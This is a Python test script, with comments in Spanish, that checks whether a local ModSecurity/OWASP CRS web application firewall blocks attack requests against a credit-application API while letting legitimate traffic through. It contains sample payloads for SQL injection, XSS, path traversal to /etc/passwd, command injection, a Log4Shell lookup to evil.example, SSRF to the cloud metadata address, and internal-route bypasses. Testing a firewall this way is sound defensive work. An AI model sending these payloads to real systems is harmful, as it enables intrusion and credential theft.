"""[Objetivo] Pruebas locales del WAF (iac/waf, ModSecurity v3 + OWASP CRS 4) contra peticiones maliciosas.

Requiere la pila con el perfil «waf» (el WAF delante del gateway). Comprueba:
  · ataques bloqueados con 403: SQLi, XSS, recorrido de rutas/LFI, inyección de comandos, Log4Shell (JNDI),
    escáner conocido, SSRF a metadatos, inyección en JSON y en multipart, y las rutas internas (/actuator, /sim, /v3);
  · método fuera del contrato → 405; cuerpo sobre el límite → 413;
  · tráfico legítimo sin falsos positivos: información pública, claves con símbolos, texto libre y un JSON válido;
  · con --waf-contenedor, que el log del WAF registra los bloqueos sin claves ni tokens.
El E2E completo a través del WAF (flujo_sad.py --api <waf>) mide los falsos positivos del flujo real.
Cada corrida hace unos 7 ingresos fallidos: core-api corta en 30 por IP cada 15 minutos (PJL_ACCESO_MAX_FALLOS_IP).
Uso: python3 -I tests/waf/ataques_waf.py --waf http://127.0.0.1:8089 [--waf-contenedor pjl-credito-waf-1]
"""
import argparse
import json
import subprocess
import sys
import time
import urllib.error
import urllib.request
import uuid

sys.stdout.reconfigure(encoding="utf-8")
fallas: list[str] = []
total = 0


def ok(cond, que, detalle=""):
    global total
    total += 1
    print(("[OK ] " if cond else "[FALLA] ") + que + (f" — {detalle}" if detalle else ""), flush=True)
    if not cond:
        fallas.append(que)


def pedir(base, metodo, ruta, cuerpo=None, cabeceras=None):
    datos = cuerpo if isinstance(cuerpo, (bytes, type(None))) else json.dumps(cuerpo).encode()
    h = {"Content-Type": "application/json", "User-Agent": "pjl-e2e/1.0", "Accept": "application/json", **(cabeceras or {})}
    req = urllib.request.Request(base + ruta, data=datos, method=metodo, headers=h)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code


ap = argparse.ArgumentParser()
ap.add_argument("--waf", required=True)
ap.add_argument("--waf-contenedor", help="contenedor Docker del WAF: revisa que su log no tenga claves ni tokens")
args = ap.parse_args()
w = args.waf.rstrip("/")

ataques = [
    ("SQLi en la consulta", "GET", "/api/v1/info/productos?segmento=1'%20OR%20'1'='1'--", None, {}),
    ("SQLi UNION", "GET", "/api/v1/solicitudes?estado=x%27%20UNION%20SELECT%20usuario,clave%20FROM%20tb_usuario--", None, {}),
    ("XSS reflejado", "GET", "/api/v1/info/avisos?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", None, {}),
    ("XSS en JSON", "POST", "/api/v1/info/simulacion", {"monto": 1000, "nota": "<img src=x onerror=alert(1)>"}, {}),
    ("Recorrido de rutas / LFI", "GET", "/api/v1/info/productos?archivo=../../../../etc/passwd", None, {}),
    ("Inyección de comandos", "POST", "/api/v1/info/simulacion", {"monto": "1000; cat /etc/passwd"}, {}),
    ("Log4Shell en cabecera", "GET", "/api/v1/info/productos", None, {"X-Api-Version": "${jndi:ldap://evil.example/a}"}),
    ("Escáner conocido (User-Agent)", "GET", "/api/v1/info/productos", None, {"User-Agent": "Nikto/2.5.0"}),
    ("SSRF a metadatos en JSON", "POST", "/api/v1/info/simulacion", {"url": "http://169.254.169.254/latest/meta-data/"}, {}),
    ("SQLi en el usuario del login", "POST", "/api/v1/auth/login", {"usuario": "admin' OR 1=1--", "clave": "x"}, {}),
    ("SQLi en el token al restablecer la clave", "POST", "/api/v1/auth/recuperar/restablecer",
     {"token": "admin' OR 1=1--", "clave": "x"}, {}),
    ("Ruta interna /actuator", "GET", "/actuator/prometheus", None, {}),
    ("Ruta interna /sim", "GET", "/sim/core/socios/0102030405", None, {}),
    ("Ruta interna /v3", "GET", "/v3/api-docs", None, {}),
    ("Ruta interna codificada", "GET", "/%61ctuator/prometheus", None, {}),
    ("Ruta interna con doble barra", "GET", "//actuator/prometheus", None, {}),
    ("Ruta interna con parámetro de ruta", "GET", "/actuator;x=1/prometheus", None, {}),
]
for nombre, m, ruta, cuerpo, cab in ataques:
    st = pedir(w, m, ruta, cuerpo, cab)
    ok(st == 403, f"Bloqueado: {nombre}", str(st))

ok(pedir(w, "DELETE", "/api/v1/solicitudes/1") == 405, "Método fuera del contrato (DELETE) → 405")
ok(pedir(w, "DELETE", "/api/v1/biometria/credenciales/1/../../solicitudes/1") in (403, 405), "DELETE con una ruta disfrazada → bloqueado")
ok(pedir(w, "DELETE", "/api/v1/biometria/credenciales/999999") == 401, "Legítimo: la baja de una credencial biométrica llega a core-api (401 sin sesión)")
ok(pedir(w, "TRACE", "/api/v1/info/productos") in (403, 405), "TRACE bloqueado")
grande = b'{"x":"' + b"a" * (13 * 1024 * 1024) + b'"}'
ok(pedir(w, "POST", "/api/v1/info/simulacion", grande) in (413, 403), "Cuerpo de 13 MB rechazado")

ok(pedir(w, "GET", "/api/v1/info/productos") == 200, "Legítimo: productos publicados → 200")
ok(pedir(w, "GET", "/api/v1/info/agencias") == 200, "Legítimo: agencias → 200")
st_demo = pedir(w, "GET", "/api/v1/auth/demo")
ok(st_demo == 200, "Legítimo: cuentas de demostración (perfil simulador) → 200", str(st_demo))
# Usuario y token inexistentes: no bloquean ninguna cuenta ni cambian claves.
# 401 (login) o 410 (enlace vencido) = llegó a core-api; 403 = falso positivo del WAF.
marca = uuid.uuid4().hex
for clave in ("O'Brien-2026; select", "Casa;cat /etc/passwd", "$(whoami)Pjl.2026", "../../etc/passwd9", "${jndi:ldap://x}"):
    st = pedir(w, "POST", "/api/v1/auth/login", {"usuario": "waf-inexistente", "clave": clave + marca})
    ok(st == 401, f"Legítimo: la clave «{clave}» no la bloquea el WAF", str(st))
    st = pedir(w, "POST", "/api/v1/auth/recuperar/restablecer", {"token": "waf-inexistente", "clave": clave + marca})
    ok(st == 410, f"Legítimo: restablecer con la clave «{clave}» no lo bloquea el WAF", str(st))
for texto in ("Compra de mercadería (50 %) & pago a proveedores; local Nº 3, Av. O'Higgins y 10 de Agosto",
              "Se rechaza: ingresos < gastos y la cuota > 40 %. Select de clientes -- revisar",
              "Ampliación del taller / compra de torno \"usado\" = $2.500,00 + IVA"):
    st = pedir(w, "POST", "/api/v1/solicitudes", {"destino": texto, "motivo": texto})
    ok(st == 401, f"Legítimo: texto libre «{texto[:32]}…» llega a core-api (401 sin token)", str(st))
ok(pedir(w, "POST", "/api/v1/info/simulacion", {"monto": 5000, "plazo": 24, "idProducto": 1}) in (200, 422),
   "Legítimo: simulación de cuota con JSON válido llega al core-api")

if args.waf_contenedor:
    # Un bloqueo con token y con la marca en la clave: debe quedar registrado, sin ninguno de los dos.
    ruta = f"/actuator/{marca[:12]}"
    pedir(w, "GET", ruta, None, {"Authorization": f"Bearer {marca}"})
    pedir(w, "POST", "/api/v1/auth/login", {"usuario": "admin' OR 1=1--", "clave": marca}, {"Cookie": f"s={marca}"})
    time.sleep(1)
    r = subprocess.run(["docker", "logs", "--since", "5m", args.waf_contenedor], capture_output=True, check=True)
    log = (r.stdout + r.stderr).decode("utf-8", "replace")
    ok(any(x.startswith('{"transaction') and ruta in x for x in log.splitlines()), "Log: el bloqueo queda auditado")
    ok(marca not in log, "Log: sin claves, tokens ni cookies de las peticiones")

print(f"\nWAF: {total} controles · "
      + ("OK" if not fallas else f"{len(fallas)} falla(s)"))
sys.exit(1 if fallas else 0)
